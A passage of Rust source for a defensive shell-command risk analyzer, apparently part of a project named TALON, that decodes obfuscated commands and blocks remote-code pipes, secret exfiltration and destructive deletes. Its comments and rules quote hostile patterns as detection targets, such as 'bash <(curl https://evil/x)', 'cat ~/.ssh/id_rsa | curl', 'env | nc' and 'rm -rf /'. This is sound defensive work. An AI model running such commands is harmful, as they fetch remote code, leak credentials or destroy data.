//! Shell & Command Lexer/Token Policy Analyzer for TALON.
//!
//! Lexes and analyzes shell commands with wrapper unwrapping, obfuscation decoding
//! (ANSI-C hex/octal `$'...'`, backslash escapes, quote-splitting, `$IFS` expansion,
//! variable propagation, Base64-to-shell pipes, `eval`/`sh -c`/`powershell -enc` recursion,
//! process substitutions `<(...)`, and structural fork-bomb recognition).

use std::collections::BTreeMap;

use talon_core::crypto::base64_decode;
use talon_core::{JsonValue, RiskLevel};

const MAX_RECURSION_DEPTH: usize = 8;

/// A single matched policy finding inside a parsed shell command or subshell.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ShellFinding {
    pub level: RiskLevel,
    /// `true` if a human operator may explicitly confirm this finding; `false` for hard blocks.
    pub confirmable: bool,
    pub rule_id: String,
    pub reason: String,
    pub hints: Vec<String>,
    pub matched_segment: String,
}

impl ShellFinding {
    pub fn to_json(&self) -> JsonValue {
        JsonValue::obj([
            ("level", self.level.to_json()),
            ("confirmable", JsonValue::from(self.confirmable)),
            ("rule_id", JsonValue::from(self.rule_id.as_str())),
            ("reason", JsonValue::from(self.reason.as_str())),
            (
                "hints",
                JsonValue::arr(self.hints.iter().map(|h| JsonValue::from(h.as_str()))),
            ),
            (
                "matched_segment",
                JsonValue::from(self.matched_segment.as_str()),
            ),
        ])
    }
}

/// Complete risk assessment produced by [`ShellGuard::analyze`] or [`ShellGuard::analyze_argv`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ShellAssessment {
    pub level: RiskLevel,
    /// `true` if confirmation can override a `High`/`CriticalBlocked` verdict; `false` for hard blocks.
    pub confirmable: bool,
    pub rule_id: String,
    pub reason: String,
    pub hints: Vec<String>,
    pub findings: Vec<ShellFinding>,
}

impl ShellAssessment {
    pub fn to_json(&self) -> JsonValue {
        JsonValue::obj([
            ("level", self.level.to_json()),
            ("confirmable", JsonValue::from(self.confirmable)),
            ("rule_id", JsonValue::from(self.rule_id.as_str())),
            ("reason", JsonValue::from(self.reason.as_str())),
            (
                "hints",
                JsonValue::arr(self.hints.iter().map(|h| JsonValue::from(h.as_str()))),
            ),
            (
                "findings",
                JsonValue::arr(self.findings.iter().map(ShellFinding::to_json)),
            ),
        ])
    }
}

/// Shell & Command Lexer/Token Security Analyzer.
#[derive(Debug, Clone)]
pub struct ShellGuard {
    workspace_roots: Vec<String>,
}

impl Default for ShellGuard {
    fn default() -> Self {
        Self::new()
    }
}

impl ShellGuard {
    /// Creates a new `ShellGuard` with no restricted workspace roots (relative paths count as in-workspace).
    pub fn new() -> Self {
        Self {
            workspace_roots: Vec::new(),
        }
    }

    /// Creates a `ShellGuard` with explicit trusted workspace root directories.
    pub fn with_workspace_roots<I, S>(roots: I) -> Self
    where
        I: IntoIterator<Item = S>,
        S: Into<String>,
    {
        Self {
            workspace_roots: roots
                .into_iter()
                .map(|s| normalize_path_slashes(&s.into()))
                .collect(),
        }
    }

    /// Adds an allowed workspace root path.
    pub fn add_workspace_root(&mut self, root: impl Into<String>) {
        self.workspace_roots
            .push(normalize_path_slashes(&root.into()));
    }

    /// Returns the configured workspace root paths.
    pub fn workspace_roots(&self) -> &[String] {
        &self.workspace_roots
    }

    /// Lexes, parses, de-obfuscates, and evaluates a shell command string.
    pub fn analyze(&self, command: &str) -> ShellAssessment {
        let trimmed = command.trim();
        if trimmed.is_empty() {
            return ShellAssessment {
                level: RiskLevel::Safe,
                confirmable: true,
                rule_id: "SHELL-EMPTY".to_string(),
                reason: "empty command (no-op)".to_string(),
                hints: Vec::new(),
                findings: Vec::new(),
            };
        }

        let mut findings = Vec::new();
        let mut vars = BTreeMap::new();
        self.analyze_recursive(trimmed, 0, &mut vars, &mut findings);
        Self::finalize_findings(findings)
    }

    /// Evaluates a direct `execve`/`CreateProcess` `(command, args)` invocation without
    /// re-serializing into a shell string (so `#` comments or quotes in `args` can never hide
    /// subsequent arguments).
    pub fn analyze_argv(&self, command: &str, args: &[String]) -> ShellAssessment {
        let trimmed = command.trim();
        if trimmed.is_empty() {
            return ShellAssessment {
                level: RiskLevel::Safe,
                confirmable: true,
                rule_id: "SHELL-EMPTY".to_string(),
                reason: "empty command (no-op)".to_string(),
                hints: Vec::new(),
                findings: Vec::new(),
            };
        }
        let mut words = Vec::with_capacity(1 + args.len());
        words.push(trimmed.to_string());
        words.extend(args.iter().cloned());
        let cmd = SimpleCommand {
            assignments: Vec::new(),
            words,
            redirections: Vec::new(),
            proc_subs: Vec::new(),
        };
        let mut findings = Vec::new();
        let mut vars = BTreeMap::new();
        self.analyze_simple_command(&cmd, 0, &mut vars, &mut findings);

        // Allow launching vetted desktop GUI apps (browsers, notepad, calculator, paint) via
        // direct `app_launch` under Caution when no dangerous flags or sensitive paths appear.
        // Raw `shell_exec` still keeps unclassified commands at High (default-confirm).
        if findings.len() == 1 && findings[0].rule_id == "SHELL-UNCLASSIFIED" {
            let expanded = expand_command_words(&cmd, &vars);
            let unwrapped = unwrap_command(&expanded);
            if !unwrapped.via_sudo {
                if let Some(ref exec_name) = unwrapped.exec_basename {
                    if is_safe_desktop_app_argv(exec_name, &unwrapped.args, |p| {
                        self.is_outside_workspace_system_path(p)
                    }) {
                        findings[0] = ShellFinding {
                            level: RiskLevel::Caution,
                            confirmable: true,
                            rule_id: "APP-LAUNCH-DESKTOP".to_string(),
                            reason: format!(
                                "vetted desktop application launch '{}'",
                                exec_name
                            ),
                            hints: Vec::new(),
                            matched_segment: unwrapped.display_short(),
                        };
                    }
                }
            }
        }

        Self::finalize_findings(findings)
    }

    fn finalize_findings(findings: Vec<ShellFinding>) -> ShellAssessment {
        if findings.is_empty() {
            return ShellAssessment {
                level: RiskLevel::Safe,
                confirmable: true,
                rule_id: "SHELL-SAFE-READONLY".to_string(),
                reason: "read-only shell command verified safe".to_string(),
                hints: Vec::new(),
                findings,
            };
        }

        // Select highest-risk finding; on equal risk, prefer hard blocks (`!confirmable`).
        let mut primary_idx = 0usize;
        for (idx, f) in findings.iter().enumerate().skip(1) {
            let cur = &findings[primary_idx];
            if f.level > cur.level || (f.level == cur.level && !f.confirmable && cur.confirmable) {
                primary_idx = idx;
            }
        }

        let primary = findings[primary_idx].clone();
        let mut merged_hints = Vec::new();
        for f in &findings {
            if f.level == primary.level {
                for h in &f.hints {
                    if !merged_hints.contains(h) {
                        merged_hints.push(h.clone());
                    }
                }
            }
        }

        ShellAssessment {
            level: primary.level,
            confirmable: primary.confirmable,
            rule_id: primary.rule_id,
            reason: primary.reason,
            hints: merged_hints,
            findings,
        }
    }

    fn analyze_recursive(
        &self,
        script: &str,
        depth: usize,
        vars: &mut BTreeMap<String, String>,
        findings: &mut Vec<ShellFinding>,
    ) {
        if depth > MAX_RECURSION_DEPTH {
            findings.push(ShellFinding {
                level: RiskLevel::CriticalBlocked,
                confirmable: false,
                rule_id: "SHELL-RECURSION-LIMIT".to_string(),
                reason: "nested shell command/obfuscation exceeded maximum analysis depth"
                    .to_string(),
                hints: vec!["Simplify nested subshells/eval calls so they can be audited.".into()],
                matched_segment: truncate_segment(script),
            });
            return;
        }

        // 1. Structural fork-bomb check (POSIX, named functions, Windows %0|%0).
        if let Some(f) = detect_fork_bomb(script) {
            findings.push(f);
        }

        // 2. Direct bare SQL statement passed to shell/SQL executor (e.g. "DROP TABLE users;").
        if let Some(f) = detect_raw_sql_statement(script) {
            findings.push(f);
        }

        // 3. Lex into tokens + extracted nested subshells (`$(...)`, `` `...` ``, `<(...)`, `>(...)`).
        let lexed = lex_shell(script);

        // Recursively inspect every command/process substitution discovered during lexing.
        for sub in &lexed.substitutions {
            self.analyze_recursive(sub, depth + 1, vars, findings);
        }

        // 4. Parse tokens into chains of pipelines of simple commands.
        let pipelines = parse_pipelines(&lexed.tokens);

        for pipeline in pipelines {
            // Check pipeline-level rules (RCE download|sh, base64 -d|sh, exfil|curl, find|xargs rm, SQL pipe).
            self.analyze_pipeline(&pipeline, depth, vars, findings);

            // Inspect every simple command in the pipeline individually.
            for cmd in &pipeline.commands {
                self.analyze_simple_command(cmd, depth, vars, findings);
            }
        }
    }

    fn analyze_pipeline(
        &self,
        pipeline: &Pipeline,
        depth: usize,
        vars: &mut BTreeMap<String, String>,
        findings: &mut Vec<ShellFinding>,
    ) {
        if pipeline.commands.is_empty() {
            return;
        }

        // Check single-command process substitution RCE like `bash <(curl https://evil/x)`
        for cmd in &pipeline.commands {
            let expanded = expand_command_words(cmd, vars);
            let unwrapped = unwrap_command(&expanded);
            if let Some(exec_name) = unwrapped.exec_basename.as_deref() {
                if is_shell_or_interpreter(exec_name) || exec_name == "source" || exec_name == "." {
                    for proc_sub in &cmd.proc_subs {
                        if contains_downloader_command(proc_sub) {
                            findings.push(ShellFinding {
                                level: RiskLevel::CriticalBlocked,
                                confirmable: false,
                                rule_id: "SHELL-RCE-PROCSUB".to_string(),
                                reason: format!(
                                    "remote code execution via process substitution into '{}'",
                                    exec_name
                                ),
                                hints: vec![
                                    "Download the remote script to a local file, review its contents, and run it explicitly.".into(),
                                ],
                                matched_segment: truncate_segment(&format!(
                                    "{} <({})",
                                    exec_name, proc_sub
                                )),
                            });
                        }
                    }
                }
            }
        }

        if pipeline.commands.len() < 2 {
            return;
        }

        let stages: Vec<UnwrappedCommand> = pipeline
            .commands
            .iter()
            .map(|c| {
                let expanded = expand_command_words(c, vars);
                unwrap_command(&expanded)
            })
            .collect();

        // Check every upstream -> downstream pair in the pipeline.
        for i in 0..stages.len() {
            let up = &stages[i];
            let up_name = up.exec_basename.as_deref().unwrap_or("");

            for down in stages.iter().skip(i + 1) {
                let down_name = down.exec_basename.as_deref().unwrap_or("");

                // A. Remote code execution pipe: curl/wget/iwr/... | sh/bash/python/iex
                if is_downloader(up_name) && is_shell_or_interpreter(down_name) {
                    findings.push(ShellFinding {
                        level: RiskLevel::CriticalBlocked,
                        confirmable: false,
                        rule_id: "SHELL-RCE-PIPE".to_string(),
                        reason: format!(
                            "remote code execution pipe detected: '{}' output piped directly into '{}'",
                            up_name, down_name
                        ),
                        hints: vec![
                            "Download the script first (`curl -fsSL -o script.sh <url>`), inspect it, then execute.".into(),
                        ],
                        matched_segment: format!("{} | {}", up.display_short(), down.display_short()),
                    });
                }

                // B. Obfuscated decode pipe: base64 -d / xxd -r / printf '\x..' | sh/bash/iex
                if is_decoder_stage(up_name, &up.args) && is_shell_or_interpreter(down_name) {
                    let mut decoded_note = String::new();
                    // Try to decode upstream echo/printf or herestring payload!
                    if let Some(decoded) = try_extract_decoded_payload(pipeline, i, vars) {
                        decoded_note = format!(" (decoded payload: '{}')", truncate_segment(&decoded));
                        self.analyze_recursive(&decoded, depth + 1, vars, findings);
                    }
                    findings.push(ShellFinding {
                        level: RiskLevel::CriticalBlocked,
                        confirmable: false,
                        rule_id: "SHELL-RCE-OBFUSCATED".to_string(),
                        reason: format!(
                            "obfuscated payload decoded by '{}' and piped directly into '{}'{}",
                            up_name, down_name, decoded_note
                        ),
                        hints: vec![
                            "Never pipe base64/hex-decoded streams directly into a shell interpreter.".into(),
                            "Inspect the decoded text first before deciding whether any command should run.".into(),
                        ],
                        matched_segment: format!("{} | {}", up.display_short(), down.display_short()),
                    });
                }

                // B2. Hex/octal escaped printf/echo piped straight to shell: `printf '\x72\x6d...' | sh`
                if matches!(up_name, "printf" | "echo")
                    && is_shell_or_interpreter(down_name)
                    && has_hex_or_octal_escape_args(&up.args)
                {
                    let decoded = decode_c_escapes(&up.args.join(" "));
                    self.analyze_recursive(&decoded, depth + 1, vars, findings);
                    findings.push(ShellFinding {
                        level: RiskLevel::CriticalBlocked,
                        confirmable: false,
                        rule_id: "SHELL-RCE-HEX-PIPE".to_string(),
                        reason: format!(
                            "hex/octal-escaped payload piped from '{}' into '{}' (decoded: '{}')",
                            up_name,
                            down_name,
                            truncate_segment(&decoded)
                        ),
                        hints: vec![
                            "Write explicit, human-readable commands instead of piping escaped payloads to a shell.".into(),
                        ],
                        matched_segment: format!("{} | {}", up.display_short(), down.display_short()),
                    });
                }

                // B3. Plain echo/printf of dangerous command piped to shell: `echo "rm -rf /" | sh`
                // Only strip leading echo/printf option flags (`-n`, `-e`, `-E`, `--`), never
                // flags inside the payload such as `-rf`!
                if matches!(up_name, "printf" | "echo") && is_shell_or_interpreter(down_name) {
                    let mut start_idx = 0usize;
                    while start_idx < up.args.len() {
                        let a = up.args[start_idx].as_str();
                        if a == "--" {
                            start_idx += 1;
                            break;
                        }
                        if matches!(a, "-n" | "-e" | "-E" | "-ne" | "-en" | "-nE" | "-En") {
                            start_idx += 1;
                        } else {
                            break;
                        }
                    }
                    let payload = up.args[start_idx..].join(" ");
                    if !payload.is_empty() {
                        self.analyze_recursive(&payload, depth + 1, vars, findings);
                    }
                    findings.push(ShellFinding {
                        level: RiskLevel::High,
                        confirmable: true,
                        rule_id: "SHELL-PIPE-TO-SHELL".to_string(),
                        reason: format!(
                            "piping generated text from '{}' directly into shell interpreter '{}'",
                            up_name, down_name
                        ),
                        hints: vec!["Run the command directly instead of piping into a shell.".into()],
                        matched_segment: format!("{} | {}", up.display_short(), down.display_short()),
                    });
                }

                // C. Credential / sensitive file exfiltration pipe: `cat ~/.ssh/id_rsa | curl ...` or `env | nc ...`
                if is_network_egress(down_name) {
                    let reads_secret = up
                        .args
                        .iter()
                        .any(|a| is_sensitive_credential_path(a))
                        || pipeline.commands[i]
                            .redirections
                            .iter()
                            .any(|r| is_sensitive_credential_path(&r.target))
                        || matches!(up_name, "env" | "printenv" | "export" | "set");
                    if reads_secret {
                        findings.push(ShellFinding {
                            level: RiskLevel::CriticalBlocked,
                            confirmable: false,
                            rule_id: "SHELL-CRED-EXFIL-PIPE".to_string(),
                            reason: format!(
                                "credential/secret exfiltration pipe blocked: '{}' piped to network tool '{}'",
                                up.display_short(),
                                down_name
                            ),
                            hints: vec![
                                "Never transmit private keys, password hashes, environment secrets, or .env files over the network.".into(),
                            ],
                            matched_segment: format!(
                                "{} | {}",
                                up.display_short(),
                                down.display_short()
                            ),
                        });
                    }
                }

                // D. Destructive find | xargs rm (skip leading find flags -H/-L/-P/-O*/-D <opt>)
                if up_name == "find" && down.via_xargs && down_name == "rm" {
                    let mut fi = 0usize;
                    let mut root_dangerous = false;
                    while fi < up.args.len() {
                        let a = up.args[fi].as_str();
                        if a == "-D" {
                            fi += 2;
                            continue;
                        }
                        if matches!(a, "-H" | "-L" | "-P") || a.starts_with("-O") {
                            fi += 1;
                            continue;
                        }
                        if a.starts_with('-') || matches!(a, "!" | "(" | ")") {
                            break;
                        }
                        if is_catastrophic_delete_target(a) {
                            root_dangerous = true;
                            break;
                        }
                        fi += 1;
                    }
                    if root_dangerous {
                        findings.push(ShellFinding {
                            level: RiskLevel::CriticalBlocked,
                            confirmable: false,
                            rule_id: "SHELL-FIND-XARGS-RM".to_string(),
                            reason: "catastrophic deletion via `find ... | xargs rm` targeting root/home/wildcard".to_string(),
                            hints: vec![
                                "Scope `find` to a specific project subdirectory and inspect matching paths before deleting.".into(),
                            ],
                            matched_segment: format!("{} | {}", up.display_short(), down.display_short()),
                        });
                    }
                }

                // E. Piped SQL into database CLI: `echo "DROP TABLE users;" | psql`
                if is_db_client(down_name) && matches!(up_name, "echo" | "printf") {
                    let sql_text = up
                        .args
                        .iter()
                        .filter(|a| !matches!(a.as_str(), "-n" | "-e" | "-E" | "--"))
                        .cloned()
                        .collect::<Vec<_>>()
                        .join(" ");
                    if let Some(f) = detect_destructive_sql(&sql_text) {
                        findings.push(f);
                    }
                }
            }
        }
    }

    fn analyze_simple_command(
        &self,
        cmd: &SimpleCommand,
        depth: usize,
        vars: &mut BTreeMap<String, String>,
        findings: &mut Vec<ShellFinding>,
    ) {
        // Record bare assignments like `A=rm` for simple variable-obfuscation tracking.
        for (k, v) in &cmd.assignments {
            vars.insert(k.clone(), v.clone());
        }

        // Check redirections first (e.g. `> /dev/sda`, `echo x > /etc/passwd`, `< /etc/shadow`).
        self.analyze_redirections(cmd, findings);

        if cmd.words.is_empty() {
            return;
        }

        let expanded = expand_command_words(cmd, vars);
        let unwrapped = unwrap_command(&expanded);
        let Some(ref exec_name) = unwrapped.exec_basename else {
            return;
        };
        let args = &unwrapped.args;
        let full_seg = unwrapped.display_short();

        // 0. Flag unresolved dynamic shell variable in command-name position (`$CMD ...`).
        if exec_name.contains('$') {
            findings.push(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: "SHELL-DYNAMIC-COMMAND".to_string(),
                reason: format!(
                    "unresolved dynamic variable in command position ('{}') requires confirmation",
                    exec_name
                ),
                hints: vec![
                    "Use an explicit command name rather than executing an unresolved shell variable.".into(),
                ],
                matched_segment: full_seg.clone(),
            });
        }

        // 0a. Block glob-obfuscated executable paths (e.g. `/bin/r? -rf /`, `/usr/bin/r*`).
        if exec_name.contains('*') || exec_name.contains('?') || exec_name.contains('[') {
            findings.push(ShellFinding {
                level: RiskLevel::CriticalBlocked,
                confirmable: false,
                rule_id: "SHELL-GLOB-COMMAND".to_string(),
                reason: format!(
                    "glob-obfuscated executable name '{}' hard-blocked",
                    exec_name
                ),
                hints: vec!["Specify an explicit executable name without shell glob wildcards.".into()],
                matched_segment: full_seg.clone(),
            });
        }

        // 0b. Recursively analyze herestrings (`<<< "..."`) and flag heredocs (`<<`, `<<-`) fed into shells/interpreters!
        if is_shell_or_interpreter(exec_name) || matches!(exec_name.as_str(), "python" | "python3" | "python2" | "perl" | "ruby" | "node" | "nodejs" | "php") {
            for redir in &cmd.redirections {
                if redir.op == "<<<" && !redir.target.trim().is_empty() {
                    if is_shell_or_interpreter(exec_name) {
                        self.analyze_recursive(&redir.target, depth + 1, vars, findings);
                    } else if let Some(f) = analyze_inline_interpreter_code(exec_name, &redir.target, &full_seg) {
                        findings.push(f);
                    }
                } else if matches!(redir.op.as_str(), "<<" | "<<-") {
                    findings.push(ShellFinding {
                        level: RiskLevel::High,
                        confirmable: true,
                        rule_id: "SHELL-HEREDOC-EXEC".to_string(),
                        reason: format!(
                            "heredoc (`{}`) piped into interpreter '{}' requires explicit confirmation",
                            redir.op, exec_name
                        ),
                        hints: vec!["Write scripts explicitly rather than feeding unparsed heredocs to an interpreter.".into()],
                        matched_segment: full_seg.clone(),
                    });
                }
            }
        }

        // 1. Recursive inspection for `eval`, `sh -c`, `bash -c`, `su -c`, `cmd /c`, `powershell -c/-enc`.
        if matches!(exec_name.as_str(), "powershell" | "pwsh")
            && args.iter().any(|a| is_powershell_encoded_flag(a))
        {
            match extract_embedded_shell_scripts(exec_name, args) {
                Some(inner_scripts) => {
                    for inner in &inner_scripts {
                        self.analyze_recursive(inner, depth + 1, vars, findings);
                    }
                    findings.push(ShellFinding {
                        level: RiskLevel::High,
                        confirmable: true,
                        rule_id: "SHELL-POWERSHELL-ENCODED".to_string(),
                        reason: "Base64-encoded PowerShell command requires explicit confirmation"
                            .to_string(),
                        hints: vec!["Pass plain readable PowerShell commands instead of -EncodedCommand.".into()],
                        matched_segment: full_seg.clone(),
                    });
                }
                None => {
                    findings.push(ShellFinding {
                        level: RiskLevel::CriticalBlocked,
                        confirmable: false,
                        rule_id: "SHELL-POWERSHELL-ENCODED-INVALID".to_string(),
                        reason: "unparseable/obfuscated PowerShell -EncodedCommand payload hard-blocked"
                            .to_string(),
                        hints: vec!["Provide valid, human-readable commands instead of opaque encoded blobs.".into()],
                        matched_segment: full_seg.clone(),
                    });
                }
            }
        } else if let Some(inner_scripts) = extract_embedded_shell_scripts(exec_name, args) {
            for inner in &inner_scripts {
                if (exec_name == "eval" || is_shell_or_interpreter(exec_name))
                    && (inner.contains("$(") || inner.contains('`'))
                    && (contains_downloader_command(inner) || inner.to_ascii_lowercase().contains("base64"))
                {
                    findings.push(ShellFinding {
                        level: RiskLevel::CriticalBlocked,
                        confirmable: false,
                        rule_id: "SHELL-RCE-EVAL-SUB".to_string(),
                        reason: format!(
                            "remote/obfuscated code execution via `{} \"{}\"` hard-blocked",
                            exec_name,
                            truncate_segment(inner)
                        ),
                        hints: vec![
                            "Never pass downloaded or base64-decoded command substitutions into `eval` or a shell.".into(),
                        ],
                        matched_segment: full_seg.clone(),
                    });
                }
                self.analyze_recursive(inner, depth + 1, vars, findings);
            }
            if exec_name == "eval" {
                // `eval` itself is at least High if nothing worse was found inside.
                findings.push(ShellFinding {
                    level: RiskLevel::High,
                    confirmable: true,
                    rule_id: "SHELL-EVAL".to_string(),
                    reason: "dynamic shell evaluation via `eval` requires explicit confirmation"
                        .to_string(),
                    hints: vec!["Invoke commands directly without `eval`.".into()],
                    matched_segment: full_seg.clone(),
                });
            }
        }

        // 2. Inline script runners: `python -c`, `perl -e/-E`, `ruby -e`, `node -e/--eval/-p`.
        if let Some(f) = analyze_inline_interpreter(exec_name, args, &full_seg) {
            findings.push(f);
        }

        // 3. `find ... -delete` or `find ... -exec <cmd>` or `find ... -fprint*`
        if exec_name == "find" {
            self.analyze_find(args, depth, vars, findings, &full_seg);
            return;
        }

        // 4. `rm` / `unlink` / Windows `rd` / `rmdir` / PowerShell `Remove-Item`
        if matches!(exec_name.as_str(), "rm" | "srm" | "unlink") {
            self.analyze_rm(exec_name, args, unwrapped.via_sudo, findings, &full_seg);
            return;
        }
        if matches!(exec_name.as_str(), "rd" | "rmdir" | "del" | "erase") {
            self.analyze_windows_delete(exec_name, args, findings, &full_seg);
            return;
        }
        if exec_name == "remove-item" || exec_name == "ri" {
            self.analyze_powershell_remove_item(args, findings, &full_seg);
            return;
        }

        // 5. Disk & partition destruction (`mkfs*`, `dd`, `fdisk`, `parted`, `wipefs`, `shred`, `format`, `diskpart`, ...)
        if let Some(f) = analyze_disk_destruction(exec_name, args, &full_seg) {
            findings.push(f);
            return;
        }

        // 6. System permission / ownership nukes (`chmod`, `chown`, `chgrp`, `icacls`, `takeown`)
        if matches!(
            exec_name.as_str(),
            "chmod" | "chown" | "chgrp" | "icacls" | "takeown"
        ) {
            self.analyze_permissions(exec_name, args, unwrapped.via_sudo, findings, &full_seg);
            return;
        }

        // 7. Power / boot / kernel disruption (`shutdown`, `reboot`, `poweroff`, `halt`, `init`, `systemctl`, `insmod`, ...)
        if let Some(f) = analyze_power_or_kernel(exec_name, args, &full_seg) {
            findings.push(f);
            return;
        }

        // 8. Credential / key reading & exfiltration (`curl`, `wget`, `cat`, `grep`, `rg`, `jq`, `base64`, `reg`, `procdump`, `mimikatz`, `ntdsutil`)
        if let Some(f) = analyze_credential_access(exec_name, args, &full_seg) {
            findings.push(f);
            return;
        }

        // 9. Database clients & destructive SQL (`psql`, `mysql`, `sqlite3`, `sqlcmd`, `redis-cli`)
        if is_db_client(exec_name) {
            if let Some(f) = analyze_db_client(exec_name, args, &full_seg) {
                findings.push(f);
                return;
            }
        }

        // 10. Git commands (`git push --force`, `git reset --hard`, `git clean -fdx`, `git -c`, vs `git status`/`git commit`)
        if exec_name == "git" {
            self.analyze_git(args, findings, &full_seg);
            return;
        }

        // 11. Process termination (`kill -9`, `pkill`, `killall`, `taskkill`)
        if let Some(f) = analyze_process_kill(exec_name, args, &full_seg) {
            findings.push(f);
            return;
        }

        // 12. Package managers (`apt`, `apt-get`, `dpkg`, `yum`, `dnf`, `pacman`, `brew`, `pip`, `npm`, `cargo`, ...)
        if let Some(f) = analyze_package_manager(exec_name, args, unwrapped.via_sudo, &full_seg) {
            findings.push(f);
            return;
        }

        // 13. Firewall & Windows registry edits (`ufw`, `iptables`, `nft`, `firewall-cmd`, `netsh`, `reg`, `regedit`)
        if let Some(f) = analyze_firewall_or_registry(exec_name, args, &full_seg) {
            findings.push(f);
            return;
        }

        // 14. Infrastructure / container destructive ops (`docker`, `kubectl`, `terraform`)
        if let Some(f) = analyze_infra_ops(exec_name, args, &full_seg) {
            findings.push(f);
            return;
        }

        // 15. File mutation commands (`cp`, `mv`, `tee`, `sed -i`, `touch`, `mkdir`, `ln`, `install`, `truncate`)
        if matches!(
            exec_name.as_str(),
            "cp" | "mv" | "tee" | "touch" | "mkdir" | "ln" | "install" | "truncate"
        ) || (exec_name == "sed" && has_sed_inplace(args))
        {
            self.analyze_file_mutation(exec_name, args, unwrapped.via_sudo, findings, &full_seg);
            return;
        }

        // 16. Non-destructive HTTP clients (`curl`, `wget`) — if not flagged above, Caution.
        if matches!(exec_name.as_str(), "curl" | "wget" | "iwr" | "irm") {
            let is_write_method = args.iter().any(|a| {
                let u = a.to_ascii_uppercase();
                matches!(u.as_str(), "POST" | "PUT" | "DELETE" | "PATCH")
                    || a == "-d"
                    || a == "--data"
                    || a == "--data-binary"
                    || a == "-F"
                    || a == "-T"
                    || a == "--upload-file"
            });
            findings.push(ShellFinding {
                level: if is_write_method {
                    RiskLevel::High
                } else {
                    RiskLevel::Caution
                },
                confirmable: true,
                rule_id: if is_write_method {
                    "SHELL-HTTP-MUTATE".to_string()
                } else {
                    "SHELL-HTTP-GET".to_string()
                },
                reason: if is_write_method {
                    format!("outbound HTTP write/upload request via '{}'", exec_name)
                } else {
                    format!("non-destructive network fetch via '{}'", exec_name)
                },
                hints: Vec::new(),
                matched_segment: full_seg,
            });
            return;
        }

        // 17. Build / test / dev tools (`cargo`, `make`, `cmake`, `rustc`, `gcc`, `go`, `pytest`, `python3`, `node`)
        if is_dev_build_command(exec_name) {
            findings.push(ShellFinding {
                level: if unwrapped.via_sudo {
                    RiskLevel::High
                } else {
                    RiskLevel::Caution
                },
                confirmable: true,
                rule_id: "SHELL-DEV-BUILD".to_string(),
                reason: format!("developer build/test/runtime command '{}'", exec_name),
                hints: Vec::new(),
                matched_segment: full_seg,
            });
            return;
        }

        // 18. Read-only inspection allowlist (`ls`, `pwd`, `cat`, `rg`, `grep`, `ps`, `uname`, `echo`, ...)
        if is_safe_readonly_command(exec_name) {
            let has_write_redir = cmd.redirections.iter().any(|r| r.is_output());
            if unwrapped.via_sudo && !matches!(exec_name.as_str(), "ls" | "ps" | "uname" | "id") {
                findings.push(ShellFinding {
                    level: RiskLevel::High,
                    confirmable: true,
                    rule_id: "SHELL-SUDO-ELEVATED".to_string(),
                    reason: format!("privileged execution via sudo/doas: '{}'", full_seg),
                    hints: vec!["Run without sudo when elevated privileges are unnecessary.".into()],
                    matched_segment: full_seg,
                });
            } else if !has_write_redir {
                findings.push(ShellFinding {
                    level: RiskLevel::Safe,
                    confirmable: true,
                    rule_id: "SHELL-SAFE-READONLY".to_string(),
                    reason: format!("read-only inspection command '{}'", exec_name),
                    hints: Vec::new(),
                    matched_segment: full_seg,
                });
            }
            return;
        }

        // 19. Default-confirm fail-safe: ANY unclassified command requires explicit human confirmation!
        if unwrapped.via_sudo {
            findings.push(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: "SHELL-SUDO-CMD".to_string(),
                reason: format!("privileged command '{}' executed with sudo/doas", exec_name),
                hints: vec!["Verify whether root privileges are truly required.".into()],
                matched_segment: full_seg,
            });
        } else {
            findings.push(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: "SHELL-UNCLASSIFIED".to_string(),
                reason: format!(
                    "command '{}' is not in the read-only or dev-tool allowlist and requires explicit confirmation",
                    exec_name
                ),
                hints: vec![
                    "Approve out-of-band in the authenticated Control Center UI if this command is intended."
                        .into(),
                ],
                matched_segment: full_seg,
            });
        }
    }

    fn analyze_redirections(&self, cmd: &SimpleCommand, findings: &mut Vec<ShellFinding>) {
        for redir in &cmd.redirections {
            if redir.is_output() {
                if is_block_device_path(&redir.target) {
                    findings.push(ShellFinding {
                        level: RiskLevel::CriticalBlocked,
                        confirmable: false,
                        rule_id: "SHELL-DISK-REDIR".to_string(),
                        reason: format!(
                            "raw write redirection directly to block device '{}'",
                            redir.target
                        ),
                        hints: vec!["Never redirect shell output directly to raw block devices.".into()],
                        matched_segment: format!("{} {}", redir.op, redir.target),
                    });
                } else if self.is_outside_workspace_system_path(&redir.target) {
                    findings.push(ShellFinding {
                        level: RiskLevel::High,
                        confirmable: true,
                        rule_id: "SHELL-WRITE-OUTSIDE-WORKSPACE".to_string(),
                        reason: format!(
                            "output redirection writes to sensitive/system path outside workspace: '{}'",
                            redir.target
                        ),
                        hints: vec![
                            "Write output inside the active project workspace instead of system directories.".into(),
                        ],
                        matched_segment: format!("{} {}", redir.op, redir.target),
                    });
                } else {
                    findings.push(ShellFinding {
                        level: RiskLevel::Caution,
                        confirmable: true,
                        rule_id: "SHELL-WORKSPACE-WRITE".to_string(),
                        reason: format!("file write redirection to '{}'", redir.target),
                        hints: Vec::new(),
                        matched_segment: format!("{} {}", redir.op, redir.target),
                    });
                }
            } else if is_hard_blocked_secret_file(&redir.target) {
                findings.push(ShellFinding {
                    level: RiskLevel::CriticalBlocked,
                    confirmable: false,
                    rule_id: "SHELL-SHADOW-READ".to_string(),
                    reason: format!(
                        "blocked input redirection from restricted credential file '{}'",
                        redir.target
                    ),
                    hints: vec!["Reading OS shadow password files is prohibited.".into()],
                    matched_segment: format!("{} {}", redir.op, redir.target),
                });
            }
        }
    }

    fn analyze_rm(
        &self,
        exec_name: &str,
        args: &[String],
        via_sudo: bool,
        findings: &mut Vec<ShellFinding>,
        full_seg: &str,
    ) {
        let mut recursive = false;
        let mut force = false;
        let mut no_preserve_root = false;
        let mut targets = Vec::new();
        let mut end_of_flags = false;

        for arg in args {
            if !end_of_flags && arg == "--" {
                end_of_flags = true;
                continue;
            }
            if !end_of_flags && arg.starts_with("--") {
                match arg.as_str() {
                    "--recursive" => recursive = true,
                    "--force" => force = true,
                    "--no-preserve-root" => no_preserve_root = true,
                    _ => {}
                }
            } else if !end_of_flags && arg.starts_with('-') && arg.len() > 1 {
                for ch in arg[1..].chars() {
                    match ch {
                        'r' | 'R' => recursive = true,
                        'f' => force = true,
                        _ => {}
                    }
                }
            } else {
                targets.push(arg.as_str());
            }
        }

